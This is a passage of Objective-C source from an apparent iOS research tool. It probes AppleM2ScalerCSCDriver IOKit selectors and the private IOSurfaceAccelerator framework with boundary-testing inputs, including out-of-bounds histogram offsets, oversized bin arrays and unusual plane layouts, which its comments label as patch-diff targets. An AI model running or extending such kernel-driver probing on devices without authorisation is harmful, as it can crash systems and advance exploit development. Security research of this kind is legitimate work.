        kern_return_t rk9_withSc = io->callMethod(m2Conn, 9, NULL, 0, s9Pair, 16, s9OutSc, &s9OutScCnt, NULL, NULL);
        uint64_t s7In = 0; uint8_t s7Out[64] = {0}; size_t s7OutSz = 64;
        kern_return_t rk7_out = io->callMethod(m2Conn, 7, NULL, 0, &s7In, 8, NULL, NULL, s7Out, &s7OutSz);
        uint64_t s7_1 = 1; uint8_t s7Out1[64] = {0}; size_t s7Out1Sz = 64;
        kern_return_t rk7_one = io->callMethod(m2Conn, 7, NULL, 0, &s7_1, 8, NULL, NULL, s7Out1, &s7Out1Sz);
        [report appendFormat:@"  M2Scaler detail: sel11=0x%x(sz=%zu,q=[0x%llx,0x%llx,0x%llx,0x%llx]) sel9=[%@] nz16=0x%x pair16=0x%x out=0x%x(osz=%zu) sc=0x%x(oc=%u,v=0x%llx) sel7=(z=0x%x/osz=%zu,o=0x%x/osz=%zu)\n",
         m2k11, m2CapsSz, m2q[0], m2q[1], m2q[2], m2q[3], [s9Res componentsJoinedByString:@","], rk9_nz16, rk9_pair16,
         rk9_withOut, s9OutSz, rk9_withSc, s9OutScCnt, s9OutSc[0], rk7_out, s7OutSz, rk7_one, s7Out1Sz];

        // Probe AppleM2ScalerCSCDriver sel[0..15] across ucTypes 1..8 and inspect sel[7]/sel[9]/sel[11]
        NSMutableArray<NSString *> *m2UcDiffs = [NSMutableArray array];
        size_t m2ExtSzs[] = { 8, 16, 32, 64, 128, 256, 512, 664, 1024, 2048 };
        for (uint32_t ut = 1; ut <= 8; ut++) {
            kp_io_connect_t uConn = 0;
            if (io->serviceOpen(m2Svc, mach_task_self(), ut, &uConn) == KERN_SUCCESS && uConn) {
                NSMutableArray<NSString *> *uhits = [NSMutableArray array];
                for (uint32_t us = 0; us <= 15; us++) {
                    if (us == 5 || us == 11) continue;
                    for (size_t si = 0; si < sizeof(m2ExtSzs) / sizeof(m2ExtSzs[0]); si++) {
                        uint8_t uIn[2048] = {0};
                        if (liveSid) memcpy(uIn, &liveSid, sizeof(liveSid));
                        uint8_t uOut[664] = {0}; size_t uOutSz = sizeof(uOut);
                        kern_return_t ur = io->callMethod(uConn, us, NULL, 0, uIn, m2ExtSzs[si], NULL, NULL, uOut, &uOutSz);
                        if (ur != (kern_return_t)0xe00002c7 && ur != (kern_return_t)0xe00002c2) {
                            [uhits addObject:[NSString stringWithFormat:@"%u(st%zu)=0x%x", us, m2ExtSzs[si], ur]];
                            break;
                        }
                    }
                }
                if (uhits.count) {
                    [m2UcDiffs addObject:[NSString stringWithFormat:@"t%u=[%@]", ut, [uhits componentsJoinedByString:@","]]];
                }
                io->serviceClose(uConn);
            }
        }
        // Probe sel[9] with varied output sizes and non-zero struct patterns (Comm API / HCU / TransformSurfaceData candidates)
        uint64_t s9Desc[4] = { (uint64_t)liveSid, 64, 64, 0x1000 };
        size_t s9OutSizes[] = { 16, 64, 256, 664, 1024, 2048 };
        NSMutableArray<NSString *> *s9OutProbes = [NSMutableArray array];
        for (size_t oi = 0; oi < sizeof(s9OutSizes) / sizeof(s9OutSizes[0]); oi++) {
            uint8_t oBuf[2048] = {0}; size_t oLen = s9OutSizes[oi];
            kern_return_t r9 = io->callMethod(m2Conn, 9, NULL, 0, s9Desc, 16, NULL, NULL, oBuf, &oLen);
            [s9OutProbes addObject:[NSString stringWithFormat:@"o%zu=0x%x(%zu)", s9OutSizes[oi], r9, oLen]];
        }
        // Dump non-zero sel[11] caps indices
        NSMutableArray<NSString *> *s11Nz = [NSMutableArray array];
        for (size_t qi = 0; qi < sizeof(m2Caps) / 8 && s11Nz.count < 16; qi++) {
            uint64_t qv = 0; memcpy(&qv, m2Caps + qi * 8, 8);
            if (qv) [s11Nz addObject:[NSString stringWithFormat:@"@%zu=0x%llx", qi * 8, qv]];
        }
        [report appendFormat:@"  M2Scaler uc1..8=[%@] sel9_out=[%@] sel11_nz=[%@]\n",
         m2UcDiffs.count ? [m2UcDiffs componentsJoinedByString:@" "] : @"same_as_t0",
         [s9OutProbes componentsJoinedByString:@","],
         [s11Nz componentsJoinedByString:@","]];
        io->serviceClose(m2Conn);
    }
    if (m2Svc) io->objectRelease(m2Svc);

    [KPLog.shared append:@"[iokit.selectors] start IOSurfaceAccelerator probe"];
    // 3B) IOSurfaceAccelerator.framework (AppleM2ScalerCSCDriver userspace client & 27.2/27.3b1 bounds target)
    void *isaFw = dlopen("/System/Library/PrivateFrameworks/IOSurfaceAccelerator.framework/IOSurfaceAccelerator", RTLD_LAZY);
    if (isaFw) {
        const char *isaSyms[] = {
            "IOSurfaceAcceleratorGetTypeID",
            "IOSurfaceAcceleratorCreate",
            "IOSurfaceAcceleratorGetID",
            "IOSurfaceAcceleratorGetServiceObject",
            "IOSurfaceAcceleratorTransferSurface",
            "IOSurfaceAcceleratorTransferSurfaceWithSwap",
            "IOSurfaceAcceleratorTransformSurface",
            "IOSurfaceAcceleratorBlitSurface",
            "IOSurfaceAcceleratorGetHistogram",
            "IOSurfaceAcceleratorSetProperties",
            "IOSurfaceAcceleratorGetDiag"
        };
        NSMutableArray<NSString *> *isaPresent = [NSMutableArray array];
        for (size_t i = 0; i < sizeof(isaSyms) / sizeof(isaSyms[0]); i++) {
            if (dlsym(isaFw, isaSyms[i]) != NULL) {
                [isaPresent addObject:[NSString stringWithUTF8String:isaSyms[i] + 20]]; // strip "IOSurfaceAccelerator"
            }
        }
        typedef CFTypeID (*KPISAGetTypeIDFn)(void);
        typedef kern_return_t (*KPISACreateFn)(CFAllocatorRef, CFDictionaryRef, CFTypeRef *);
        typedef kern_return_t (*KPISAGetIDFn)(CFTypeRef, uint64_t *);
        typedef kp_io_service_t (*KPISAGetSvcFn)(CFTypeRef, kp_io_service_t *);
        typedef kern_return_t (*KPISATransferFn)(CFTypeRef, IOSurfaceRef, IOSurfaceRef, CFDictionaryRef, void *, void *, void *);
        typedef kern_return_t (*KPISATransformFn)(CFTypeRef, IOSurfaceRef, IOSurfaceRef, CFDictionaryRef, void *, void *, void *, void *);

        KPISAGetTypeIDFn fTypeId = (KPISAGetTypeIDFn)dlsym(isaFw, "IOSurfaceAcceleratorGetTypeID");
        KPISACreateFn fCreate = (KPISACreateFn)dlsym(isaFw, "IOSurfaceAcceleratorCreate");
        KPISAGetIDFn fGetId = (KPISAGetIDFn)dlsym(isaFw, "IOSurfaceAcceleratorGetID");
        KPISAGetSvcFn fGetSvc = (KPISAGetSvcFn)dlsym(isaFw, "IOSurfaceAcceleratorGetServiceObject");
        KPISATransferFn fTransfer = (KPISATransferFn)dlsym(isaFw, "IOSurfaceAcceleratorTransferSurface");
        KPISATransformFn fTransform = (KPISATransformFn)dlsym(isaFw, "IOSurfaceAcceleratorTransformSurface");

        const char *isaKeySyms[] = {
            "kIOSurfaceAcceleratorSymmetricTransformKey",
            "kIOSurfaceAcceleratorDitherControl",
            "kIOSurfaceAcceleratorSharpener",
            "kIOSurfaceAcceleratorForceMaxSpeedKey",
            "kIOSurfaceAcceleratorHistogramBinMode",
            "kIOSurfaceAcceleratorHistogramOffsetX",
            "kIOSurfaceAcceleratorHistogramOffsetY",
            "kIOSurfaceAcceleratorHistogramWidth",
            "kIOSurfaceAcceleratorHistogramHeight",
            "kIOSurfaceAcceleratorBorderFillX",
            "kIOSurfaceAcceleratorBorderFillY",
            "kIOSurfaceAcceleratorDisablePseudoLinearScaling",
            "kIOSurfaceAcceleratorAlphaOverride",
            "kIOSurfaceAcceleratorUnwireSurfaceKey",
            "kIOSurfaceAcceleratorZeroFill",
            "kIOSurfaceAcceleratorSkipAsyncCallback"
        };
        NSMutableArray<NSString *> *isaKeysFound = [NSMutableArray array];
        NSMutableDictionary *isaOpts = [NSMutableDictionary dictionary];
        NSMutableDictionary *isaKeyMap = [NSMutableDictionary dictionary];
        for (size_t ki = 0; ki < sizeof(isaKeySyms) / sizeof(isaKeySyms[0]); ki++) {
            CFStringRef *kPtr = (CFStringRef *)dlsym(isaFw, isaKeySyms[ki]);
            if (kPtr && *kPtr) {
                NSString *kStr = (__bridge NSString *)(*kPtr);
                NSString *shortName = [NSString stringWithUTF8String:isaKeySyms[ki] + 21];
                [isaKeysFound addObject:[NSString stringWithFormat:@"%@(%@)", shortName, kStr]];
                isaKeyMap[shortName] = kStr;
                if (strcmp(isaKeySyms[ki], "kIOSurfaceAcceleratorSymmetricTransformKey") == 0) {
                    isaOpts[kStr] = @1;
                }
            }
        }

        CFTypeID tid = fTypeId ? fTypeId() : 0;
        CFTypeRef accel = NULL;
        kern_return_t ckr = fCreate ? fCreate(kCFAllocatorDefault, NULL, &accel) : (kern_return_t)0xe00002c7;
        uint64_t accId = 0;
        kern_return_t idKr = (accel && fGetId) ? fGetId(accel, &accId) : (kern_return_t)0xe00002c7;
        kp_io_service_t accSvcOut = 0;
        kp_io_service_t accSvc = (accel && fGetSvc) ? fGetSvc(accel, &accSvcOut) : 0;
        kern_return_t xferKr = (kern_return_t)0xe00002c7;
        kern_return_t xferScaleKr = (kern_return_t)0xe00002c7;
        kern_return_t xferOptKr = (kern_return_t)0xe00002c7;
        kern_return_t xferYuvKr = (kern_return_t)0xe00002c7;
        if (accel && fTransfer && liveSurf) {
            NSDictionary *dstProps = @{
                (__bridge NSString *)kIOSurfaceWidth: @64,
                (__bridge NSString *)kIOSurfaceHeight: @64,
                (__bridge NSString *)kIOSurfaceBytesPerElement: @4,
                (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'BGRA')
            };
            IOSurfaceRef dstSurf = IOSurfaceCreate((__bridge CFDictionaryRef)dstProps);
            if (dstSurf) {
                xferKr = fTransfer(accel, liveSurf, dstSurf, NULL, NULL, NULL, NULL);
                if (isaOpts.count) {
                    xferOptKr = fTransfer(accel, liveSurf, dstSurf, (__bridge CFDictionaryRef)isaOpts, NULL, NULL, NULL);
                }
                CFRelease(dstSurf);
            }
            NSDictionary *scaleProps = @{
                (__bridge NSString *)kIOSurfaceWidth: @128,
                (__bridge NSString *)kIOSurfaceHeight: @128,
                (__bridge NSString *)kIOSurfaceBytesPerElement: @4,
                (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'BGRA')
            };
            IOSurfaceRef scaleSurf = IOSurfaceCreate((__bridge CFDictionaryRef)scaleProps);
            if (scaleSurf) {
                xferScaleKr = fTransfer(accel, liveSurf, scaleSurf, NULL, NULL, NULL, NULL);
                CFRelease(scaleSurf);
            }
            NSDictionary *yuvProps = @{
                (__bridge NSString *)kIOSurfaceWidth: @64,
                (__bridge NSString *)kIOSurfaceHeight: @64,
                (__bridge NSString *)kIOSurfaceBytesPerElement: @2,
                (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'2vuy')
            };
            IOSurfaceRef yuvSurf = IOSurfaceCreate((__bridge CFDictionaryRef)yuvProps);
            IOSurfaceRef dst2 = IOSurfaceCreate((__bridge CFDictionaryRef)dstProps);
            if (yuvSurf && dst2) {
                xferYuvKr = fTransfer(accel, yuvSurf, dst2, NULL, NULL, NULL, NULL);
            }
            if (yuvSurf) CFRelease(yuvSurf);
            if (dst2) CFRelease(dst2);
        }
        [report appendFormat:@"  IOSurfaceAccelerator: loaded=YES tid=%lu create=0x%x(ref=%p) id=0x%x(0x%llx) svc=(0x%x,out=0x%x) xfer=(bgra=0x%x,scale=0x%x,opt=0x%x,yuv=0x%x) syms=[%@] keys=[%@]\n",
         (unsigned long)tid, (unsigned)ckr, (const void *)accel, (unsigned)idKr, accId, accSvc, accSvcOut,
         (unsigned)xferKr, (unsigned)xferScaleKr, (unsigned)xferOptKr, (unsigned)xferYuvKr,
         [isaPresent componentsJoinedByString:@","], [isaKeysFound componentsJoinedByString:@","]];

        // Extended IOSurfaceAccelerator bounds & TransformSurface / planar 420v / histogram options probes (27.2/27.3 targets)
        if (accel && fTransfer && liveSurf) {
            NSDictionary *bgra64Props = @{
                (__bridge NSString *)kIOSurfaceWidth: @64,
                (__bridge NSString *)kIOSurfaceHeight: @64,
                (__bridge NSString *)kIOSurfaceBytesPerElement: @4,
                (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'BGRA')
            };
            IOSurfaceRef dstBgra = IOSurfaceCreate((__bridge CFDictionaryRef)bgra64Props);
            kern_return_t trKr = (dstBgra && fTransform) ? fTransform(accel, liveSurf, dstBgra, NULL, NULL, NULL, NULL, NULL) : (kern_return_t)0xe00002c7;

            // Histogram options + boundary offsets via TransferSurface
            NSMutableDictionary *histOpts = [NSMutableDictionary dictionary];
            if (isaKeyMap[@"HistogramBinMode"]) histOpts[isaKeyMap[@"HistogramBinMode"]] = @1;
            if (isaKeyMap[@"HistogramOffsetX"]) histOpts[isaKeyMap[@"HistogramOffsetX"]] = @0;
            if (isaKeyMap[@"HistogramOffsetY"]) histOpts[isaKeyMap[@"HistogramOffsetY"]] = @0;
            if (isaKeyMap[@"HistogramWidth"]) histOpts[isaKeyMap[@"HistogramWidth"]] = @32;
            if (isaKeyMap[@"HistogramHeight"]) histOpts[isaKeyMap[@"HistogramHeight"]] = @32;
            kern_return_t histKr = dstBgra ? fTransfer(accel, liveSurf, dstBgra, (__bridge CFDictionaryRef)histOpts, NULL, NULL, NULL) : (kern_return_t)0xe00002c7;

            NSMutableDictionary *histOobOpts = [histOpts mutableCopy];
            if (isaKeyMap[@"HistogramOffsetX"]) histOobOpts[isaKeyMap[@"HistogramOffsetX"]] = @60;
            if (isaKeyMap[@"HistogramWidth"]) histOobOpts[isaKeyMap[@"HistogramWidth"]] = @32;
            kern_return_t histOobKr = dstBgra ? fTransfer(accel, liveSurf, dstBgra, (__bridge CFDictionaryRef)histOobOpts, NULL, NULL, NULL) : (kern_return_t)0xe00002c7;

            NSMutableDictionary *extraOpts = [NSMutableDictionary dictionary];
            if (isaKeyMap[@"BorderFillX"]) extraOpts[isaKeyMap[@"BorderFillX"]] = @4;
            if (isaKeyMap[@"BorderFillY"]) extraOpts[isaKeyMap[@"BorderFillY"]] = @4;
            if (isaKeyMap[@"Sharpener"]) extraOpts[isaKeyMap[@"Sharpener"]] = @1;
            if (isaKeyMap[@"DitherControl"]) extraOpts[isaKeyMap[@"DitherControl"]] = @1;
            if (isaKeyMap[@"ZeroFill"]) extraOpts[isaKeyMap[@"ZeroFill"]] = @1;
            if (isaKeyMap[@"UnwireSurfaceKey"]) extraOpts[isaKeyMap[@"UnwireSurfaceKey"]] = @1;
            kern_return_t extraKr = dstBgra ? fTransfer(accel, liveSurf, dstBgra, (__bridge CFDictionaryRef)extraOpts, NULL, NULL, NULL) : (kern_return_t)0xe00002c7;

            // Planar 420v (NV12) IOSurface creation & transfer (validateBufferRegions / plane offset target)
            NSDictionary *nv12Props = @{
                (__bridge NSString *)kIOSurfaceWidth: @64,
                (__bridge NSString *)kIOSurfaceHeight: @64,
                (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'420v'),
                @"IOSurfacePlaneInfo": @[
                    @{ @"IOSurfacePlaneWidth": @64, @"IOSurfacePlaneHeight": @64, @"IOSurfacePlaneBytesPerRow": @64, @"IOSurfacePlaneOffset": @0, @"IOSurfacePlaneSize": @(64 * 64) },
                    @{ @"IOSurfacePlaneWidth": @32, @"IOSurfacePlaneHeight": @32, @"IOSurfacePlaneBytesPerRow": @64, @"IOSurfacePlaneOffset": @(64 * 64), @"IOSurfacePlaneSize": @(64 * 32) }
                ]
            };
            IOSurfaceRef nv12Surf = IOSurfaceCreate((__bridge CFDictionaryRef)nv12Props);
            kern_return_t nv12ToBgraKr = (nv12Surf && dstBgra) ? fTransfer(accel, nv12Surf, dstBgra, NULL, NULL, NULL, NULL) : (kern_return_t)0xe00002c7;
            kern_return_t bgraToNv12Kr = (nv12Surf && dstBgra) ? fTransfer(accel, liveSurf, nv12Surf, NULL, NULL, NULL, NULL) : (kern_return_t)0xe00002c7;
            kern_return_t trNv12Kr = (nv12Surf && dstBgra && fTransform) ? fTransform(accel, nv12Surf, dstBgra, (__bridge CFDictionaryRef)isaOpts, NULL, NULL, NULL, NULL) : (kern_return_t)0xe00002c7;
            // Probe planar boundary with tight plane size and extra options (DisablePseudoLinearScaling / AlphaOverride)
            NSMutableDictionary *scaleOpts = [NSMutableDictionary dictionary];
            if (isaKeyMap[@"DisablePseudoLinearScaling"]) scaleOpts[isaKeyMap[@"DisablePseudoLinearScaling"]] = @1;
            if (isaKeyMap[@"AlphaOverride"]) scaleOpts[isaKeyMap[@"AlphaOverride"]] = @255;
            if (isaKeyMap[@"SkipAsyncCallback"]) scaleOpts[isaKeyMap[@"SkipAsyncCallback"]] = @1;
            kern_return_t scaleOptKr = (dstBgra && fTransform) ? fTransform(accel, liveSurf, dstBgra, (__bridge CFDictionaryRef)scaleOpts, NULL, NULL, NULL, NULL) : (kern_return_t)0xe00002c7;
            if (nv12Surf) CFRelease(nv12Surf);
            if (dstBgra) CFRelease(dstBgra);

            // Create with properties dictionary test
            CFTypeRef accelOpt = NULL;
            kern_return_t cOptKr = fCreate ? fCreate(kCFAllocatorDefault, (__bridge CFDictionaryRef)isaOpts, &accelOpt) : (kern_return_t)0xe00002c7;
            if (accelOpt) CFRelease(accelOpt);

            // Probe AppleM2ScalerCSCDriver sel[7] & sel[9] using accId from IOSurfaceAcceleratorGetID
            kern_return_t m2Acc7 = (kern_return_t)0xe00002c7, m2Acc9 = (kern_return_t)0xe00002c7;
            CFMutableDictionaryRef m2M2 = io->matching("AppleM2ScalerCSCDriver");
            kp_io_service_t m2S2 = m2M2 ? io->getMatchingService(0, m2M2) : 0;
            kp_io_connect_t m2C2 = 0;
            if (m2S2 && io->serviceOpen(m2S2, mach_task_self(), 0, &m2C2) == KERN_SUCCESS && m2C2) {
                uint64_t a7 = accId ? accId : 1ULL;
                m2Acc7 = io->callMethod(m2C2, 7, NULL, 0, &a7, sizeof(a7), NULL, NULL, NULL, NULL);
                uint64_t a9[2] = { accId ? accId : 1ULL, (uint64_t)liveSid };
                m2Acc9 = io->callMethod(m2C2, 9, NULL, 0, a9, sizeof(a9), NULL, NULL, NULL, NULL);
                io->serviceClose(m2C2);
            }
            if (m2S2) io->objectRelease(m2S2);

            [report appendFormat:@"  IOSurfaceAccelerator ext: transform=0x%x hist=(ok:0x%x,oob:0x%x) extraOpts=0x%x nv12=(toBgra:0x%x,fromBgra:0x%x,tr:0x%x) scaleOpt=0x%x createOpt=0x%x m2Acc=(s7:0x%x,s9:0x%x)\n",
             (unsigned)trKr, (unsigned)histKr, (unsigned)histOobKr, (unsigned)extraKr,
             (unsigned)nv12ToBgraKr, (unsigned)bgraToNv12Kr, (unsigned)trNv12Kr,
             (unsigned)scaleOptKr, (unsigned)cOptKr, (unsigned)m2Acc7, (unsigned)m2Acc9];

            // Safe IOSurfaceAccelerator .tbd option keys + Comm API / Histogram bounds + M2Scaler props & 664B config probe
            const char *extraIsaKeys[] = {
                "kIOSurfaceAcceleratorComm",
                "kIOSurfaceAcceleratorHighPriority",
                "kIOSurfaceAcceleratorReadOnly",
                "kIOSurfaceAcceleratorHtpcLargeHeaders",
                "kIOSurfaceAcceleratorVraScaling",
                "kIOSurfaceAcceleratorLockInScaler",
                "kIOSurfaceAcceleratorPixelAveraging",
                "kIOSurfaceAcceleratorNoPowerEarlyBail",
                "kIOSurfaceAcceleratorHistogramMaxPixelValue",
                "kIOSurfaceAcceleratorHistogramPixelBins"
            };
            NSMutableDictionary *extraKeyMap = [NSMutableDictionary dictionary];
            for (size_t ki = 0; ki < sizeof(extraIsaKeys) / sizeof(extraIsaKeys[0]); ki++) {
                CFStringRef *kPtr = (CFStringRef *)dlsym(isaFw, extraIsaKeys[ki]);
                if (kPtr && *kPtr) {
                    NSString *shortName = [NSString stringWithUTF8String:extraIsaKeys[ki] + 21];
                    extraKeyMap[shortName] = (__bridge NSString *)(*kPtr);
                }
            }

            [KPLog.shared appendFormat:@"[iokit.selectors] IOSA 27.3 extraKeys=%lu", (unsigned long)extraKeyMap.count];
            IOSurfaceRef dstBlit = IOSurfaceCreate((__bridge CFDictionaryRef)bgra64Props);

            // Comm API slot/type boundary via verified TransferSurface signature (27.2/27.3 diff target)
            [KPLog.shared setBreadcrumb:@"iokit:iosa_comm"];
            [KPLog.shared append:@"[iokit.selectors] IOSA 27.3 comm start"];
            NSMutableArray<NSString *> *commRes = [NSMutableArray array];
            if (dstBlit && extraKeyMap[@"Comm"]) {
                NSArray *commCands = @[
                    @{ @"label": @"dict", @"val": @{} },
                    @{ @"label": @"data0", @"val": [NSData data] },
                    @{ @"label": @"arr0", @"val": @[] },
                    @{ @"label": @"str0", @"val": @"0" },
                    @{ @"label": @"data16", @"val": [NSMutableData dataWithLength:16] }
                ];
                for (NSDictionary *cand in commCands) {
                    @try {
                        NSDictionary *cOpts = @{ extraKeyMap[@"Comm"]: cand[@"val"] };
                        kern_return_t ckr2 = fTransfer(accel, liveSurf, dstBlit, (__bridge CFDictionaryRef)cOpts, NULL, NULL, NULL);
                        [commRes addObject:[NSString stringWithFormat:@"%@=0x%x", cand[@"label"], (unsigned)ckr2]];
                    } @catch (NSException *ex) {
                        [commRes addObject:[NSString stringWithFormat:@"%@=EX(%@)", cand[@"label"], ex.name]];
                    }
                }
            }

            // Extra hardware flags (per-key isolated inside @try/@catch) & histogram pixel bins / max pixel value via TransferSurface
            [KPLog.shared append:@"[iokit.selectors] IOSA 27.3 hwFlags start"];
            NSArray<NSString *> *hwFlagNames = @[
                @"HighPriority", @"ReadOnly", @"HtpcLargeHeaders",
                @"VraScaling", @"LockInScaler", @"PixelAveraging", @"NoPowerEarlyBail"
            ];
            NSMutableArray<NSString *> *hwFlagRes = [NSMutableArray array];
            if (dstBlit) {
                for (NSString *fn in hwFlagNames) {
                    NSString *fk = extraKeyMap[fn];
                    if (!fk) continue;
                    @try {
                        NSDictionary *fOpts = @{ fk: @1 };
                        kern_return_t fkr = fTransfer(accel, liveSurf, dstBlit, (__bridge CFDictionaryRef)fOpts, NULL, NULL, NULL);
                        [hwFlagRes addObject:[NSString stringWithFormat:@"%@=0x%x", fn, (unsigned)fkr]];
                    } @catch (NSException *ex) {
                        [hwFlagRes addObject:[NSString stringWithFormat:@"%@=EX(%@)", fn, ex.name]];
                    }
                }
            }

            // Histogram bin count boundary (256-bin array vs power-of-two sizes + HistogramMaxPixelValue)
            [KPLog.shared setBreadcrumb:@"iokit:iosa_bins"];
            [KPLog.shared append:@"[iokit.selectors] IOSA 27.3 bins start"];
            NSMutableArray<NSString *> *binRes = [NSMutableArray array];
            if (dstBlit && isaKeyMap[@"HistogramBinMode"]) {
                NSArray<NSNumber *> *defaultBins = @[@0, @64, @128, @192, @255];
                NSMutableArray<NSNumber *> *bins256 = [NSMutableArray arrayWithCapacity:256];
                for (int bi = 0; bi < 256; bi++) [bins256 addObject:@(bi)];
                NSMutableArray<NSNumber *> *bins257 = [bins256 mutableCopy];
                [bins257 addObject:@256];
                if (extraKeyMap[@"HistogramPixelBins"]) {
                    NSArray<NSNumber *> *binModes = @[@1, @2, @4, @8];
                    for (NSNumber *bm in binModes) {
                        [KPLog.shared appendFormat:@"[iokit.selectors] IOSA 27.3 bins mode=%d", bm.intValue];
                        @try {
                            NSMutableDictionary *bmOpts = [histOpts mutableCopy];
                            bmOpts[isaKeyMap[@"HistogramBinMode"]] = bm;
                            bmOpts[extraKeyMap[@"HistogramPixelBins"]] = bins256;
                            kern_return_t bkr = fTransfer(accel, liveSurf, dstBlit, (__bridge CFDictionaryRef)bmOpts, NULL, NULL, NULL);
                            [binRes addObject:[NSString stringWithFormat:@"%d(256)=0x%x", bm.intValue, (unsigned)bkr]];
                        } @catch (NSException *ex) {
                            [binRes addObject:[NSString stringWithFormat:@"%d(256)=EX(%@)", bm.intValue, ex.name]];
                        }
                    }
                    @try {
                        NSMutableDictionary *b257Opts = [histOpts mutableCopy];
                        b257Opts[isaKeyMap[@"HistogramBinMode"]] = @1;
                        b257Opts[extraKeyMap[@"HistogramPixelBins"]] = bins257;
                        kern_return_t b257Kr = fTransfer(accel, liveSurf, dstBlit, (__bridge CFDictionaryRef)b257Opts, NULL, NULL, NULL);
                        [binRes addObject:[NSString stringWithFormat:@"1(257)=0x%x", (unsigned)b257Kr]];
                    } @catch (NSException *ex) {
                        [binRes addObject:[NSString stringWithFormat:@"1(257)=EX(%@)", ex.name]];
                    }
                    const int extraBinCounts[] = { 258, 512, 1025, 2049 };
                    for (size_t ebi = 0; ebi < sizeof(extraBinCounts) / sizeof(extraBinCounts[0]); ebi++) {
                        int cnt = extraBinCounts[ebi];
                        NSMutableArray<NSNumber *> *eb = [NSMutableArray arrayWithCapacity:(NSUInteger)cnt];
                        for (int bi = 0; bi < cnt; bi++) [eb addObject:@(bi)];
                        @try {
                            NSMutableDictionary *ebOpts = [histOpts mutableCopy];
                            ebOpts[isaKeyMap[@"HistogramBinMode"]] = @1;
                            ebOpts[extraKeyMap[@"HistogramPixelBins"]] = eb;
                            kern_return_t ebKr = fTransfer(accel, liveSurf, dstBlit, (__bridge CFDictionaryRef)ebOpts, NULL, NULL, NULL);
                            [binRes addObject:[NSString stringWithFormat:@"1(%d)=0x%x", cnt, (unsigned)ebKr]];
                        } @catch (NSException *ex) {
                            [binRes addObject:[NSString stringWithFormat:@"1(%d)=EX(%@)", cnt, ex.name]];
                        }
                    }
                    // Also test HistogramBinMode={0,3,5} and NSData uint32 bin array (256/257/512/2049)
                    const int altModes[] = { 0, 3, 5 };
                    for (size_t ami = 0; ami < sizeof(altModes) / sizeof(altModes[0]); ami++) {
                        @try {
                            NSMutableDictionary *amOpts = [histOpts mutableCopy];
                            amOpts[isaKeyMap[@"HistogramBinMode"]] = @(altModes[ami]);
                            amOpts[extraKeyMap[@"HistogramPixelBins"]] = bins256;
                            kern_return_t amKr = fTransfer(accel, liveSurf, dstBlit, (__bridge CFDictionaryRef)amOpts, NULL, NULL, NULL);
                            [binRes addObject:[NSString stringWithFormat:@"m%d(256)=0x%x", altModes[ami], (unsigned)amKr]];
                        } @catch (NSException *ex) {
                            [binRes addObject:[NSString stringWithFormat:@"m%d(256)=EX(%@)", altModes[ami], ex.name]];
                        }
                    }
                    const int dataBinCounts[] = { 256, 257, 512, 2049 };
                    for (size_t dbi = 0; dbi < sizeof(dataBinCounts) / sizeof(dataBinCounts[0]); dbi++) {
                        int dcnt = dataBinCounts[dbi];
                        NSMutableData *dBins = [NSMutableData dataWithLength:(NSUInteger)dcnt * sizeof(uint32_t)];
                        uint32_t *dw = (uint32_t *)dBins.mutableBytes;
                        for (int bi = 0; bi < dcnt; bi++) dw[bi] = (uint32_t)bi;
                        @try {
                            NSMutableDictionary *dbOpts = [histOpts mutableCopy];
                            dbOpts[isaKeyMap[@"HistogramBinMode"]] = @2;
                            dbOpts[extraKeyMap[@"HistogramPixelBins"]] = dBins;
                            kern_return_t dbKr = fTransfer(accel, liveSurf, dstBlit, (__bridge CFDictionaryRef)dbOpts, NULL, NULL, NULL);
                            [binRes addObject:[NSString stringWithFormat:@"d2(%d)=0x%x", dcnt, (unsigned)dbKr]];
                        } @catch (NSException *ex) {
                            [binRes addObject:[NSString stringWithFormat:@"d2(%d)=EX(%@)", dcnt, ex.name]];
                        }
                    }
                    if (extraKeyMap[@"HistogramMaxPixelValue"]) {
                        [KPLog.shared append:@"[iokit.selectors] IOSA 27.3 bins 1+max+px"];
                        @try {
                            NSMutableDictionary *maxOpts = [histOpts mutableCopy];
                            maxOpts[isaKeyMap[@"HistogramBinMode"]] = @1;
                            maxOpts[extraKeyMap[@"HistogramPixelBins"]] = defaultBins;
                            maxOpts[extraKeyMap[@"HistogramMaxPixelValue"]] = @255;
                            kern_return_t mkr = fTransfer(accel, liveSurf, dstBlit, (__bridge CFDictionaryRef)maxOpts, NULL, NULL, NULL);
                            [binRes addObject:[NSString stringWithFormat:@"1+max=0x%x", (unsigned)mkr]];
                        } @catch (NSException *ex) {
                            [binRes addObject:[NSString stringWithFormat:@"1+max=EX(%@)", ex.name]];
                        }
                    }
                } else {
                    [binRes addObject:@"pixelBinsKey=MISSING"];
                }
            }
            if (dstBlit) CFRelease(dstBlit);

            // Safe bounded 420v plane offset + stride + HtpcLargeHeaders/PixelAveraging probe inside 64 KiB backing
            [KPLog.shared setBreadcrumb:@"iokit:iosa_nv12off"];
            [KPLog.shared append:@"[iokit.selectors] IOSA 27.3 nv12Off start"];
            NSDictionary *nv12OffProps = @{
                (__bridge NSString *)kIOSurfaceWidth: @64,
                (__bridge NSString *)kIOSurfaceHeight: @64,
                (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'420v'),
                (__bridge NSString *)kIOSurfaceAllocSize: @65536,
                @"IOSurfacePlaneInfo": @[
                    @{ @"IOSurfacePlaneWidth": @64, @"IOSurfacePlaneHeight": @64, @"IOSurfacePlaneBytesPerRow": @128, @"IOSurfacePlaneOffset": @4096, @"IOSurfacePlaneSize": @(128 * 64) },
                    @{ @"IOSurfacePlaneWidth": @32, @"IOSurfacePlaneHeight": @32, @"IOSurfacePlaneBytesPerRow": @128, @"IOSurfacePlaneOffset": @16384, @"IOSurfacePlaneSize": @(128 * 32) }
                ]
            };
            IOSurfaceRef nv12OffSurf = IOSurfaceCreate((__bridge CFDictionaryRef)nv12OffProps);
            IOSurfaceRef dstNvOff = IOSurfaceCreate((__bridge CFDictionaryRef)bgra64Props);
            kern_return_t nv12OffKr = (kern_return_t)0xe00002c7, nv12HtpcKr = (kern_return_t)0xe00002c7;
            if (nv12OffSurf && dstNvOff) {
                @try {
                    nv12OffKr = fTransfer(accel, nv12OffSurf, dstNvOff, NULL, NULL, NULL, NULL);
                    if (extraKeyMap[@"HtpcLargeHeaders"] && extraKeyMap[@"PixelAveraging"]) {
